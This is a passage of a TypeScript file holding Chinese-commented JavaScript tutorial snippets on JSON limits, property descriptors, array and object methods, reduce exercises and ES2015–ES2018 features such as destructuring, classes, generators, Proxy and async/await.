// ═══ JSON 的局限性 ═══
// ┌─────────────────────────────────────────────────────┐
// │ 1. undefined / 函数 / Symbol → 被忽略或转 null      │
// │ 2. BigInt(1n) → ❌ TypeError                        │
// │ 3. NaN / Infinity → null                            │
// │ 4. 日期对象 → 字符串（不会自动还原为 Date）           │
// │ 5. 循环引用 → ❌ TypeError                          │
// │ 6. 不保证属性顺序（但多数引擎按插入顺序）              │
// └─────────────────────────────────────────────────────┘

// 深拷贝的一行实现（有上述局限）
const deepClone = <T>(obj: T): T => JSON.parse(JSON.stringify(obj))

// JSON.stringify 第二个参数为数组可实现「白名单」安全序列化
console.log('✅ JSON 知识汇总')`

const codeS3_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  Object.defineProperty — 属性描述符（ES5）                   ║
 * ║  Vue 2 响应式系统的底层原理                                   ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const obj: Record<string, any> = {}

// ═══ 数据描述符：value + writable ═══
Object.defineProperty(obj, 'name', {
  value: '张三',
  writable: true,       // 可否修改值（默认 false）
  enumerable: true,     // 可被 for...in / Object.keys 遍历（默认 false）
  configurable: true,   // 可重新 defineProperty 或 delete（默认 false）
})

// ═══ 存取描述符：get + set（不能与 value/writable 共存） ═══
let _age = 25
Object.defineProperty(obj, 'age', {
  get() {
    console.log(\`[get] 读取 age: \${_age}\`)
    // 💡 这里就是 Vue 2 依赖收集的关键点
    return _age
  },
  set(val: number) {
    if (val < 0 || val > 150) throw new Error('年龄不合法')
    console.log(\`[set] age: \${_age} → \${val}\`)
    // 💡 这里就是 Vue 2 派发更新的关键点
    _age = val
  },
  enumerable: true,
  configurable: true,
})

console.log('obj.name:', obj.name)   // "张三"
obj.age = 30                         // 触发 setter → [set] age: 25 → 30
console.log('obj.age:', obj.age)     // 触发 getter → [get] 读取 age: 30

// ═══ Object.getOwnPropertyDescriptor — 查询描述符 ═══
const desc = Object.getOwnPropertyDescriptor(obj, 'age')
console.log('age descriptor:', desc)
// { get: ƒ, set: ƒ, enumerable: true, configurable: true }

// ═══ Object.defineProperties — 批量定义 ═══
Object.defineProperties(obj, {
  id: { value: 1, writable: false, enumerable: true },
  role: { value: 'admin', enumerable: true },
})

// ⚠️ writable=false 赋值不报错（非严格模式）但值不变
obj.id = 999
console.log('obj.id (不可写):', obj.id) // 仍然 1

// ⚠️ configurable=false 后不可 delete，不可重新 defineProperty
// Object.defineProperty(obj, 'id', { writable: true }) // ❌ TypeError`

const codeS3_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES5 对象工具方法：keys / create / 对象保护                  ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const obj = { a: 1, b: 2, c: 3 }

// ═══ ① Object.keys(obj) — 返回自身可枚举属性名数组 ═══
console.log('Object.keys:', Object.keys(obj)) // ['a', 'b', 'c']

// 💡 ES2017 补充: Object.values / Object.entries
// Object.values(obj)  → [1, 2, 3]
// Object.entries(obj) → [['a',1], ['b',2], ['c',3]]

// ═══ ② 属性检测：hasOwnProperty vs in ═══
console.log("obj.hasOwnProperty('a'):", obj.hasOwnProperty('a'))   // true
console.log("'a' in obj:", 'a' in obj)                              // true
console.log("'toString' in obj:", 'toString' in obj)               // true（继承！）
console.log("obj.hasOwnProperty('toString'):", obj.hasOwnProperty('toString')) // false

// ═══ ③ Object.create(proto, descriptors?) — 指定原型创建对象 ═══
const parent = { greet() { return 'hello from parent' } }
const child = Object.create(parent, {
  name: { value: 'child', enumerable: true, writable: true }
})
console.log('child.name:', child.name)          // "child"
console.log('child.greet():', child.greet())    // "hello from parent"（来自原型）
console.log('child.__proto__ === parent:', Object.getPrototypeOf(child) === parent) // true

// ═══ ④ Object.assign(target, ...sources) — 浅合并（ES2015） ═══
const target = { a: 1 }
const merged = Object.assign(target, { b: 2, c: 3 }, { c: 4 })
console.log('assign 结果:', merged)     // { a:1, b:2, c:4 } 后者覆盖
console.log('target === merged:', target === merged) // true — 直接修改 target

// ═══ ⑤ 对象保护层级：preventExtensions → seal → freeze ═══

const data = { x: 1, y: 2 }
// 1. 禁止扩展（可删可改）
Object.preventExtensions(data)
// data.z = 3     // ❌ 不能添加
delete data.x      // ✅ 可删除
data.y = 99        // ✅ 可修改

const data2 = { x: 1, y: 2 }
// 2. 密封（不可添加/删除，可修改）
Object.seal(data2)
// data2.z = 3     // ❌
// delete data2.x   // ❌
data2.x = 99       // ✅

const data3 = { x: 1, y: { inner: 2 } }
// 3. 冻结（不可添加/删除/修改）— 浅冻结！
Object.freeze(data3)
// data3.x = 99           // ❌（严格模式 TypeError）
data3.y.inner = 999       // ✅ 深层对象没被冻结！
console.log('浅冻结后 data3.y.inner:', data3.y.inner) // 999

// 💡 深冻结（递归实现）
function deepFreeze(obj: Record<string, any>) {
  Object.freeze(obj)
  Object.keys(obj).forEach(key => {
    const val = obj[key]
    if (typeof val === 'object' && val !== null && !Object.isFrozen(val)) {
      deepFreeze(val)
    }
  })
  return obj
}
console.log('✅ 对象工具方法汇总')`

const codeS3_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES5 数组其他方法：查找、排序、截取、拼接                       ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const arr = [1, 2, 3, 2, 1]

// ═══ ① indexOf / lastIndexOf — 查找位置 ═══
console.log('indexOf(2):', arr.indexOf(2))             // 1（第一个）
console.log('indexOf(2, 2):', arr.indexOf(2, 2))       // 3（从索引2开始）
console.log('lastIndexOf(2):', arr.lastIndexOf(2))     // 3
console.log('indexOf(99):', arr.indexOf(99))           // -1（未找到）
// ⚠️ 使用 === 严格比较，无法查找 NaN
console.log('indexOf(NaN):', [NaN].indexOf(NaN))       // -1（NaN ≠ NaN）

// ═══ ② join(separator?) — 数组 → 字符串 ═══
console.log("join('-'):", arr.join('-'))                // "1-2-3-2-1"
console.log("join(''):", arr.join(''))                  // "12321"

// ═══ ③ reverse / sort — 改变原数组！ ═══
const r = [1, 2, 3]
r.reverse()
console.log('reverse:', r)                              // [3, 2, 1]

const s = [30, 1, 5, 100, 20]
// ⚠️ sort 默认按字符串 Unicocde 排序！
console.log('sort 默认(错):', [...s].sort())            // [1, 100, 20, 30, 5]
// ✅ 数字排序必须提供比较函数
console.log('sort 升序:', [...s].sort((a, b) => a - b)) // [1, 5, 20, 30, 100]
console.log('sort 降序:', [...s].sort((a, b) => b - a)) // [100, 30, 20, 5, 1]

// ═══ ④ concat — 拼接，返回新数组 ═══
console.log('concat:', [1, 2].concat([3, 4], 5, [6]))  // [1, 2, 3, 4, 5, 6]

// ═══ ⑤ slice(start?, end?) — 截取，返回新数组（不改变原数组） ═══
const sl = [10, 20, 30, 40, 50]
console.log('slice(1, 3):', sl.slice(1, 3))            // [20, 30]（不含索引3）
console.log('slice(2):', sl.slice(2))                   // [30, 40, 50]
console.log('slice(-2):', sl.slice(-2))                 // [40, 50]（倒数2个）
console.log('slice():', sl.slice())                      // 浅拷贝整个数组

// ═══ ⑥ splice(start, deleteCount?, ...items) — 增删（改变原数组） ═══
const sp = [1, 2, 3, 4, 5]
sp.splice(2, 1)            // 从索引2删1个
console.log('splice 删:', sp)                           // [1, 2, 4, 5]
sp.splice(2, 0, 'a', 'b')  // 在索引2插入
console.log('splice 插:', sp)                           // [1, 2, 'a', 'b', 4, 5]
sp.splice(3, 1, 'X')       // 替换索引3
console.log('splice 替:', sp)                           // [1, 2, 'a', 'X', 4, 5]

// ═══ ⑦ Array.isArray — 可靠判断数组 ═══
console.log('Array.isArray([]):', Array.isArray([]))   // true
console.log('Array.isArray({}):', Array.isArray({}))   // false
console.log('typeof []:', typeof [])                    // "object"（区分不了！）

console.log('✅ ES5 数组方法汇总完成')`

const codeS3_practice = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 3 配套实操 — reduce 三连击（面试高频）                ║
 * ║  数组去重 / 数组求和 / 数组扁平化                              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① reduce 实现数组去重 ═══
const arr = [1, 2, 2, 3, 3, 3, 4, 5, 5]
const unique = arr.reduce((acc: number[], cur) => {
  if (!acc.includes(cur)) acc.push(cur)
  return acc
}, [])
console.log('reduce 去重:', unique) // [1, 2, 3, 4, 5]

// 更简洁：利用 Set（ES6）
const uniqueSet = [...new Set(arr)]
console.log('Set 去重:', uniqueSet) // [1, 2, 3, 4, 5]

// ═══ ② reduce 实现数组求和 ═══
const nums = [10, 20, 30, 40, 50]
const sum = nums.reduce((acc, n) => acc + n, 0)
console.log('reduce 求和:', sum) // 150

// 对象数组求和（按字段）
const items = [
  { name: '苹果', price: 5, count: 3 },
  { name: '香蕉', price: 3, count: 5 },
  { name: '橘子', price: 4, count: 2 },
]
const total = items.reduce((acc, item) => acc + item.price * item.count, 0)
console.log('reduce 总价:', total) // 5*3 + 3*5 + 4*2 = 38

// ═══ ③ reduce 实现数组扁平化（flat） ═══
const nested = [1, [2, [3, [4, 5]]]]
function myFlat(arr: any[], depth = 1): any[] {
  if (depth < 1) return arr
  return arr.reduce((acc, cur) => {
    if (Array.isArray(cur)) {
      acc.push(...myFlat(cur, depth - 1))
    } else {
      acc.push(cur)
    }
    return acc
  }, [])
}
console.log('扁平化 depth=1:', myFlat(nested, 1)) // [1, 2, [3, [4,5]]]
console.log('扁平化 depth=2:', myFlat(nested, 2)) // [1, 2, 3, [4, 5]]
console.log('扁平化 depth=3:', myFlat(nested, 3)) // [1, 2, 3, 4, 5]

// ES2019 原生 flat
console.log('flat(2):', nested.flat(2)) // [1, 2, 3, [4, 5]]
console.log('flat(Infinity):', nested.flat(Infinity)) // [1, 2, 3, 4, 5]

// ═══ ④ reduce 进阶：统计出现次数 ═══
const votes = ['A', 'B', 'A', 'C', 'B', 'A', 'A', 'C', 'B']
const count = votes.reduce((acc: Record<string, number>, vote) => {
  acc[vote] = (acc[vote] || 0) + 1
  return acc
}, {})
console.log('reduce 统计:', count) // { A: 4, B: 3, C: 2 }

// ═══ ⑤ reduce 实现 compose（函数组合） ═══
const add5 = (x: number) => x + 5
const double = (x: number) => x * 2
const square = (x: number) => x * x
const composeResult = [add5, double, square].reduce(
  (val, fn) => fn(val), 3
)
console.log('reduce compose:', composeResult) // square(double(add5(3))) = 256

console.log('✅ 阶段 3 实操完成')`

// ==================== 阶段 4：ES2015~ES2026 逐年特性 代码常量 ====================

const codeS4_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ⭐ ES2015（ES6）里程碑 — JS 分水岭，十年大版本               ║
 * ║  10大核心主题全解：变量/解构/字符串/函数/对象/数组/Set&Map/    ║
 * ║  Promise/for-of&Iterator/模块化/class/Generator/数值扩展      ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

//═══════════════════ ① 变量与解构 ═══════════════════

// ── let / const — 块级作用域 + TDZ暂死区 ──
let myName = '张三'
const PI = 3.14159
// PI = 3     // ❌ TypeError: Assignment to constant variable

{ // 块级作用域
  let myName = '李四'   // 块内独立变量，不影响外部
  const BLOCK_CONST = 1 // 只在块内有效
  console.log('块内:', myName) // "李四"
}
// console.log(BLOCK_CONST)  // ❌ ReferenceError
console.log('块外:', myName)  // "张三"（不受块内影响）

// ── 解构赋值 — 一行提取深嵌套值 ──
// 数组解构
const [first, second, ...theRest] = [10, 20, 30, 40, 50]
console.log('数组解构:', first, second, theRest)     // 10, 20, [30,40,50]
// 跳过元素
const [, , third] = [1, 2, 3]
console.log('跳过:', third)                           // 3

// 对象解构（⭐ 日常最高频使用）
const user = { id: 1, nick: '小明', role: 'admin', addr: { city: '北京' } }
const { nick, role } = user
console.log('对象解构:', nick, role)                  // "小明", "admin"
// 重命名 + 默认值
const { nick: alias, age = 18 } = user
console.log('重命名+默认:', alias, age)              // "小明", 18
// 嵌套解构
const { addr: { city } } = user
console.log('嵌套解构:', city)                        // "北京"

// 函数参数解构 — 使用场景：React 组件 props
// function UserCard({ name, age, role = 'user' }) {
//   console.log(name, age, role)
// }
// UserCard({ name: '张三', age: 28 })

// ── 展开运算符 ... — 合并/复制/剩余收集 ──
// 数组展开
const a1 = [1, 2], a2 = [3, 4]
console.log('合并数组:', [...a1, ...a2])             // [1,2,3,4]
console.log('数组副本:', [...a1])                     // [1,2] 浅拷贝
// 函数调用展开（替代 apply）
console.log('Math.max:', Math.max(...a1))             // 2

// 对象展开
const o1 = { a: 1, b: 2 }, o2 = { b: 99, c: 3 }
console.log('对象合并:', { ...o1, ...o2 })            // { a:1, b:99, c:3 } 后者覆盖

//═══════════════════ ② 字符串增强 ═══════════════════

// ── 模板字符串 \`\` — 多行 + 插值 ──
const person = '小明'
const year = 2026
console.log(\`\${person}在\${year}年学习ES2015\`)
console.log(\`多行文本
第二行
第三行  无需 \\\\n\`)

// ── includes / startsWith / endsWith ──
const url = 'https://example.com/api/users'
console.log('startsWith https:', url.startsWith('https'))   // true
console.log('endsWith /users:', url.endsWith('/users'))      // true
console.log('includes api:', url.includes('api'))            // true

// ── repeat / padStart / padEnd ──
console.log('repeat:', 'Hi'.repeat(3))               // "HiHiHi"
console.log('padStart:', '5'.padStart(3, '0'))       // "005"
console.log('padEnd:', 'abc'.padEnd(6, '.'))          // "abc..."

//═══════════════════ ③ 函数升级 ═══════════════════

// ── 箭头函数 ⭐ — 无 this/无 arguments/无 prototype ──
const add = (a: number, b: number): number => a + b
const square = (n: number) => n * 2          // 单参数省略括号
const makeObj = (name: string) => ({ name }) // 返回对象加括号
console.log('add:', add(3, 2))              // 5
console.log('obj:', makeObj('test'))        // { name: 'test' }

// ⚠️ 箭头函数 this 绑定规则：继承定义时的外层 this
// const obj = {
//   name: 'obj',
//   regular() { return this.name },  // this = obj
//   arrow: () => this.name           // this = 外层 (window/undefined)
// }
// ❌ 不能用作构造函数: new arrowFn() → TypeError
// ❌ 没有 arguments 对象，用 ...rest 替代

// ── 函数参数默认值 + rest剩余参数 ──
function greet(greeting: string, name: string = '用户') {
  console.log(\`\${greeting}, \${name}!\`)
}
greet('你好')                                       // "你好, 用户!"
greet('Hello', 'Alice')                             // "Hello, Alice!"

// rest 参数：收集剩余参数为数组
function sum(...nums: number[]) {
  return nums.reduce((a, b) => a + b, 0)
}
console.log('sum:', sum(1, 2, 3, 4, 5))            // 15

//═══════════════════ ④ 对象简写 ═══════════════════

// 属性简写、方法简写、计算属性名
const propName = 'age'
const value = 28
const obj = {
  propName,          // 等价 propName: propName
  value,             // 等价 value: value
  sayHi() { return 'Hi!' }, // 方法简写
  [propName]: value,        // 计算属性名 → age: 28
  ['prop_' + value]: value, // 动态属性名 → prop_28: 28
}
console.log('简写属性:', obj.propName)              // "age"
console.log('计算属性:', obj.age)                    // 28
console.log('方法:', obj.sayHi())                    // "Hi!"

// Object.assign — 浅拷贝合并
const merged = Object.assign({}, obj, { extra: true })
console.log('assign:', merged)
// ⚠️ 只有一层浅拷贝，嵌套对象共享引用

//═══════════════════ ⑤ 数组新增 API ═══════════════════

const arr = [10, 20, 30, 40, 50]

// find — 返回第一个满足条件的元素
console.log('find >25:', arr.find(n => n > 25))     // 30
// findIndex — 返回索引
console.log('findIndex >25:', arr.findIndex(n => n > 25)) // 2

// fill — 填充数组
console.log('fill:', new Array(5).fill(0))           // [0,0,0,0,0]
const a = [1, 2, 3, 4, 5]
a.fill('X', 1, 3)
console.log('fill 范围:', a)                         // [1,'X','X',4,5]

// copyWithin — 内部复制移动
const b = [1, 2, 3, 4, 5]
b.copyWithin(0, 3, 5) // 从索引3开始，复制到索引0
console.log('copyWithin:', b)                        // [4, 5, 3, 4, 5]

// Array.from — 类数组/可迭代对象 → 真数组
console.log('from 字符串:', Array.from('abc'))       // ['a','b','c']
console.log('from + map:', Array.from([1, 2, 3], n => n * 2)) // [2,4,6]
// 类数组转数组: Array.from(document.querySelectorAll('div'))

// Array.of — 创建数组（统一行为）
console.log('of:', Array.of(1, 2, 3))                // [1,2,3]
// 对比 new Array(3) → [empty×3] vs Array.of(3) → [3]

//═══════════════════ ⑥ 新数据结构 Set / Map ═══════════════════

// Set — 唯一值集合（自动去重）
const set = new Set([1, 2, 2, 3, 3, 3])
console.log('Set:', [...set])                         // [1,2,3]
set.add(4)
set.delete(2)
console.log('has 3:', set.has(3), 'size:', set.size)  // true, 3
set.forEach(v => console.log('set forEach:', v))
// Set 转数组: [...set] 或 Array.from(set)

// WeakSet — 弱引用 Set（只能存对象，不阻止GC回收）
// const wset = new WeakSet()
// wset.add(obj)  // obj 无其他引用时会被回收
// 不可遍历，没有 size 属性

// Map — 键值对集合（键可为任意类型）
const map = new Map<string | number, any>()
map.set('name', '小明').set(42, '数字键')
console.log('Map get:', map.get('name'), map.size)   // "小明", 2
console.log('Map keys:', [...map.keys()])            // ["name", 42]

// 遍历 Map — 有插入顺序
for (const [k, v] of map) {
  console.log(\`Map遍历: \${k} → \${v}\`)
}
// 转对象: Object.fromEntries(map) 或 [...map.entries()]

// WeakMap — 弱引用 Map（键必须是对象，不阻止GC）
// const wm = new WeakMap()
// wm.set(element, { clicks: 0 })
// 典型应用：DOM节点关联数据，节点移除后自动回收

//═══════════════════ ⑦ Promise 异步基础 ═══════════════════

// 三种状态：pending → fulfilled | rejected（不可逆）
const myPromise = new Promise<string>((resolve, reject) => {
  setTimeout(() => {
    const success = Math.random() > 0.3
    success ? resolve('✅ 成功') : reject(new Error('❌ 失败'))
  }, 100)
})
// myPromise
//   .then(val => console.log('then:', val))
//   .catch(err => console.error('catch:', err.message))
//   .finally(() => console.log('finally: 无论如何都执行'))

// 静态方法
// Promise.all([p1, p2, p3])      — 全部成功返回，一个失败全失败
// Promise.race([p1, p2, p3])     — 谁最快返回谁
// Promise.allSettled([...])       — 等所有完成（不论成败）[ES2020]
// Promise.any([...])              — 第一个成功的 [ES2021]
// Promise.resolve(val)           — 快速创建已resolve
// Promise.reject(err)            — 快速创建已reject

// Promise 链式调用
// fetch('/api/user')
//   .then(res => res.json())
//   .then(user => fetch(\`/api/orders/\${user.id}\`))
//   .then(res => res.json())
//   .then(orders => console.log(orders.length))
//   .catch(err => console.error('任一环节出错'))

//═══════════════════ ⑧ for...of + Iterator 迭代器 ═══════════════════

// for...of — 遍历可迭代对象的值
const iterables = [10, 20, 30]
for (const val of iterables) {
  console.log('for-of:', val)  // 10, 20, 30（直接得值）
}
// vs for...in — 遍历属性名/索引（含原型链！）
// for (const key in arr) → 遍历 key，包含原型上的可枚举属性

// for...of 可遍历：Array / Map / Set / String / TypedArray / arguments / NodeList
// 条件：实现 Symbol.iterator 接口

// Iterator 接口 — 自定义可迭代对象
const range = {
  from: 1,
  to: 5,
  [Symbol.iterator]() {
    let current = this.from
    return {
      next: () => ({
        done: current > this.to,
        value: current++
      })
    }
  }
}
console.log('自定义迭代器:', [...range])              // [1, 2, 3, 4, 5]

//═══════════════════ ⑨ ES Module 模块化 ═══════════════════

// 命名导出 & 默认导出
// export const API_URL = 'https://api.example.com'  // 命名导出
// export function fetchUsers() { ... }               // 命名导出
// export default class App { ... }                   // 默认导出（一个模块只一个）

// 命名导入 & 默认导入 & 全部导入
// import { fetchUsers, API_URL } from './api'       // 命名导入
// import App from './App'                            // 默认导入
// import * as utils from './utils'                   // 命名空间导入
// import { fetchUsers as getUsers } from './api'     // 重命名导入

// 动态导入（ES2020，代码分割/懒加载）
// const module = await import('./heavy-module.js')

//═══════════════════ ⑩ class / Generator / 数值扩展 ═══════════════════

// ── class 类语法 ──
class Animal {
  // 构造函数
  constructor(public name: string, public type: string) {}
  // 实例方法
  speak() { return \`\${this.name} 发出声音\` }
  // 静态方法
  static isAnimal(obj: any) { return obj instanceof Animal }
  // getter
  get description() { return \`\${this.name} (\${this.type})\` }
}
class Dog extends Animal {
  constructor(name: string, public breed: string) {
    super(name, '犬科')  // 调用父类构造（必须先于 this）
  }
  // 覆写父类方法
  speak() { return \`\${this.name} (\${this.breed}) 汪汪叫!\` }
}
const dog = new Dog('旺财', '柴犬')
console.log('class getter:', dog.description)         // "旺财 (犬科)"
console.log('class override:', dog.speak())           // "旺财 (柴犬) 汪汪叫!"
console.log('static:', Animal.isAnimal(dog))          // true
// 🔧 本质：class 是原型继承的语法糖
// typeof Dog === 'function'（类本质是函数）

// ── Generator 生成器 + yield ──
function* idGenerator() {
  let id = 1
  while (true) {
    yield id++  // 暂停并返回值
  }
}
const gen = idGenerator()
console.log('Generator:', gen.next().value)  // 1
console.log('Generator:', gen.next().value)  // 2
console.log('Generator:', gen.next().value)  // 3

// yield 表达式可双向传值
function* twoWay() {
  const a = yield '请输入 a'
  const b = yield \`a=\${a}, 请输入 b\`
  yield \`a=\${a}, b=\${b}\`
}
const tw = twoWay()
tw.next()           // { value: '请输入 a' }
tw.next(100)        // { value: 'a=100, 请输入 b' }
tw.next(200)        // { value: 'a=100, b=200' }

// 🔧 Generator + yield 是 async/await 的前身（co 库）

// ── 数值扩展 ──
console.log('二进制 0b1010:', 0b1010)           // 10
console.log('八进制 0o52:', 0o52)               // 42
console.log('十六进制 0x2a:', 0x2a)             // 42
console.log('Number.isFinite:', Number.isFinite(Infinity))   // false
console.log('Number.isNaN:', Number.isNaN(NaN))              // true（严格，不转换）
console.log('Number.isInteger:', Number.isInteger(3.0))      // true
console.log('Math.trunc:', Math.trunc(3.9))                  // 3（去小数）
console.log('Math.sign:', Math.sign(-10), Math.sign(0), Math.sign(10)) // -1, 0, 1
console.log('Math.cbrt:', Math.cbrt(27))                     // 3（立方根）

//═══════════════════ ⑪ Proxy / Reflect（ES2015 元编程） ═══════════════════

// Proxy — 拦截对象操作（Vue3 响应式核心）
const target = { count: 0 }
const proxy = new Proxy(target, {
  get(obj, prop) {
    console.log(\`读取 \${String(prop)}\`)
    return obj[prop as keyof typeof obj]
  },
  set(obj, prop, val) {
    console.log(\`设置 \${String(prop)} = \${val}\`)
    ;(obj as any)[prop] = val
    return true // 表示成功
  }
})
proxy.count = 5       // 输出: 设置 count = 5
console.log(proxy.count) // 输出: 读取 count → 5

console.log('✅ ES2015 核心特性 11 大主题汇总完成')`

const codeS4_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2016 — 小巧但实用，两个 API 日常高频使用                  ║
 * ║  Array.includes() + 幂运算符 **                             ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① Array.prototype.includes() — 数组是否包含某值 ═══
// 比 indexOf 更语义化，且能正确识别 NaN
const arr = [1, 2, NaN, 4, 5]

console.log('includes(2):', arr.includes(2))             // true
console.log('includes(3):', arr.includes(3))             // false
console.log('includes(NaN):', arr.includes(NaN))         // true ✅
// indexOf 做不到：
console.log('indexOf(NaN):', arr.indexOf(NaN))           // -1 ❌

// fromIndex 参数
console.log('includes(2, 2):', arr.includes(2, 2))       // false（从索引2开始找）

// 对比 indexOf vs includes：
// ┌───────────┬──────────┬─────────────────────┐
// │           │ indexOf  │ includes            │
// ├───────────┼──────────┼─────────────────────┤
// │ 返回值     │ 索引/-1  │ true/false          │
// │ NaN       │ 找不到 ❌ │ 能找到 ✅           │
// │ 语义       │ 找位置    │ 判断是否存在         │
// │ 类型检查   │ ===      │ SameValueZero       │
// └───────────┴──────────┴─────────────────────┘

// 实战场景：
// if (allowedUsers.includes(currentUser)) { ... }
// if (!visited.includes(url)) { visited.push(url) }

// ═══ ② 幂运算符 **（替代 Math.pow） ═══
console.log('2 ** 3:', 2 ** 3)                       // 8
console.log('2 ** 3 ** 2:', 2 ** 3 ** 2)              // 512（右结合：2 ** 9）
console.log('Math.pow(2, 10):', Math.pow(2, 10))      // 1024
// 带负数的括号
console.log('(-2) ** 3:', (-2) ** 3)                  // -8
// ❌ -2 ** 3 → SyntaxError（幂运算优先级最高，需括号）

// ═══ ③ 幂赋值运算符 **= ═══
let num = 2
num **= 3   // 等价 num = num ** 3
console.log('**=:', num)                               // 8

// 实战场景
const bytes = 2 ** 10     // 1024 (1KB)
const megaBytes = 2 ** 20 // 1048576 (1MB)

console.log('✅ ES2016 特性完成')`

const codeS4_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ⭐ ES2017 — async/await 异步终极语法糖                       ║
 * ║  Object.values/entries + padStart/padEnd + 其他               ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① async/await — 基于 Promise 的语法糖 ═══
// 让异步代码写得像同步代码一样清晰

// 模拟异步操作
function delay(ms: number): Promise<void> {
  return new Promise(resolve => setTimeout(resolve, ms))
}

async function fetchUser(id: number) {
  await delay(50)  // 等待模拟网络请求
  return { id, name: \`用户\${id}\`, role: 'member' }
}

async function fetchOrders(userId: number) {
  await delay(30)
  return [{ id: 1, userId, amount: 99 }, { id: 2, userId, amount: 199 }]
}

// 顺序执行 vs 并行执行
async function demo() {
  // ❌ 顺序执行（总耗时 = t1 + t2）
  const user1 = await fetchUser(1)
  const user2 = await fetchUser(2)
  console.log('顺序:', user1.name, user2.name)

  // ✅ 并行执行（总耗时 = max(t1, t2)）
  const [u1, u2] = await Promise.all([fetchUser(3), fetchUser(4)])
  console.log('并行:', u1.name, u2.name)

  // try/catch 捕获异步错误
  try {
    const user = await fetchUser(-1)
    // user 拥有完整类型推断
  } catch (err: any) {
    console.error('请求失败:', err.message)
  }
}
// 🔧 本质：async 函数返回 Promise，await 展开 Promise 值
// async/await 是 Generator + Promise + co 的语法糖

// ═══ ② Object.values / Object.entries — 对象→数组 ═══
const obj = { a: 1, b: 2, c: 3 }
console.log('Object.values:', Object.values(obj))       // [1, 2, 3]
console.log('Object.entries:', Object.entries(obj))     // [['a',1],['b',2],['c',3]]

// 遍历对象超方便
for (const [key, val] of Object.entries(obj)) {
  console.log(\`遍历: \${key} = \${val}\`)
}
// 实战：对象 filter
const filtered = Object.fromEntries(
  Object.entries(obj).filter(([, v]) => v > 1)
)
console.log('filter >1:', filtered)                     // { b:2, c:3 }

// ═══ ③ String.padStart / padEnd — 字符填充 ═══
console.log("'42'.padStart(5, '0'):", '42'.padStart(5, '0'))    // "00042"
console.log("'ID'.padEnd(6, '*'):", 'ID'.padEnd(6, '*'))         // "ID****"
// 实战：格式化时间
console.log('时间:', \`\${String(9).padStart(2, '0')}:\${String(5).padStart(2, '0')}\`) // "09:05"
// 实战：隐藏手机号中间四位
const phone = '13812345678'
const masked = phone.slice(0, 3).padEnd(7, '*') + phone.slice(7)
console.log('手机号:', masked)                                    // "138*****678"

// ═══ ④ Object.getOwnPropertyDescriptors — 完整属性描述 ═══
const descs = Object.getOwnPropertyDescriptors(obj)
console.log('所有描述符:')
for (const [key, desc] of Object.entries(descs)) {
  console.log(\`  \${key}: {value:\${(desc as any).value}, writable:\${desc.writable}}\`)
}
// 应用场景：深拷贝 getter/setter
// const clone = Object.defineProperties({}, Object.getOwnPropertyDescriptors(original))

// ═══ ⑤ 函数参数尾逗号（Trailing Commas） ═══
// 函数定义的最后一个参数后面允许逗号
function multiArg(
  a: number,
  b: number,
  c: number,  // ✅ ES2017 允许尾逗号
) {
  return a + b + c
}
// 好处：git diff 只显示新增行，不显示上一行的逗号变更

// ═══ ⑥ Atomics / SharedArrayBuffer — 共享内存（底层） ═══
// 用于 Web Worker 之间共享数据（高级场景）
// const sab = new SharedArrayBuffer(1024)
// const arr = new Int32Array(sab)
// Atomics.add(arr, 0, 1)  // 原子操作，线程安全
// Atomics.wait(arr, 0, 0) // 等待值变化

console.log('✅ ES2017 特性完成')`

const codeS4_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES2018 — 对象展开 + 异步迭代 + Promise.finally + 正则升级    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 对象展开运算符 ... — 解构剩余属性 ═══
const user = { id: 1, name: '张三', role: 'admin', createdAt: '2026' }

// rest 属性：收集剩余
const { id, name, ...restProps } = user
console.log('id:', id, 'name:', name)                   // 1, "张三"
console.log('剩余属性:', restProps)                     // { role:'admin', createdAt:'2026' }

// spread 属性：合并对象（后者覆盖前者）
const base = { theme: 'light', lang: 'zh' }
const override = { theme: 'dark' }
const merged = { ...base, ...override }
console.log('合并:', merged)                             // { theme:'dark', lang:'zh' }

// 实战：React/Vue 状态更新
// setState(prev => ({ ...prev, name: '新名字' }))

// ═══ ② 异步迭代器 for await...of ═══
// 遍历异步数据源（如分页 API、流式数据）
async function* asyncGen() {
  yield Promise.resolve('第1批数据')
  yield Promise.resolve('第2批数据')
  yield Promise.resolve('第3批数据')
}

// 使用 for await...of 消费
// for await (const chunk of asyncGen()) {
//   console.log('接收到:', chunk)
// }

// 实际应用：从分页 API 拉取全部数据
// async function* fetchPages(url: string) {
//   let page = 1
//   while (true) {
//     const res = await fetch(\`\${url}?page=\${page}\`)
//     const data = await res.json()
//     if (data.length === 0) break
//     yield data
//     page++
//   }
// }
// for await (const page of fetchPages('/api/users')) {
//   console.log('页数据:', page.length)
// }

// ═══ ③ Promise.prototype.finally — 无论成败都执行 ═══
// 场景：loading 开关、资源清理

let isLoading = true
function simulateRequest() {
  return new Promise<string>((resolve, reject) => {
    setTimeout(() => Math.random() > 0.5 ? resolve('成功') : reject(new Error('失败')), 100)
  })
}

// simulateRequest()
//   .then(data => console.log('结果:', data))
//   .catch(err => console.error('错误:', err.message))
//   .finally(() => {
//     isLoading = false  // ✅ 成功/失败都执行
//     console.log('请求结束')
//   })

// ═══ ④ 正则增强：dotAll模式 s-flag ═══
// s flag → . 能匹配 \\n
console.log('dotAll:', /hello.world/.test('hello\\nworld'))        // false
console.log('dotAll(s):', /hello.world/s.test('hello\\nworld'))    // true

// ═══ ⑤ 正则增强：命名捕获分组 ═══
const date = '2026-07-29'
const re = /(?<year>\\d{4})-(?<month>\\d{2})-(?<day>\\d{2})/
const match = date.match(re)
if (match?.groups) {
